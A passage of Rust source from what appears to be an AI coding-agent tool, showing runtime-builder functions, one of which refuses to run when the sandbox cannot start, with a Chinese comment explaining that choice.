    model: Option<&str>,
    workdir: &str,
    system: Option<&str>,
    mode: &SessionLoadMode,
    sandbox_override: Option<SandboxPolicy>,
    start_in_plan_mode: bool,
    prompter_override: Option<Arc<dyn PermissionPrompter>>,
) -> Result<Runtime> {
    inner_build_runtime(
        provider_override,
        provider_name_override,
        api_base,
        api_key,
        model,
        workdir,
        system,
        mode,
        sandbox_override,
        start_in_plan_mode,
        prompter_override,
        false,
    )
    .map(|(rt, _)| rt)
}

/// 带沙箱 fail-closed 的构建入口（`minicoding exec` 使用）。
///
/// `sandbox_fail_closed = true` 时沙箱不可用/初始化失败**拒绝执行**而非询问
/// 沙箱外运行——`exec` 是无人值守批量场景，`AutoApprovePrompter` 会对
/// `maybe_sandbox_fallback` 弹窗恒 `Allow`，此前可静默降级为完全无隔离执行。
///
/// # Errors
/// 同 [`inner_build_runtime`]。
#[allow(clippy::too_many_arguments)] // 透传 inner_build_runtime 参数
pub fn build_runtime_fail_closed(
    provider_override: Option<&str>,
    provider_name_override: Option<&str>,
    api_base: Option<&str>,
    api_key: Option<&str>,
    model: Option<&str>,
    workdir: &str,
    system: Option<&str>,
    mode: &SessionLoadMode,
    sandbox_override: Option<SandboxPolicy>,
    start_in_plan_mode: bool,
    prompter_override: Option<Arc<dyn PermissionPrompter>>,
) -> Result<Runtime> {
    inner_build_runtime(
        provider_override,
        provider_name_override,
        api_base,
        api_key,
        model,
        workdir,
        system,
        mode,
        sandbox_override,
        start_in_plan_mode,
        prompter_override,
        true,
    )
    .map(|(rt, _)| rt)
}
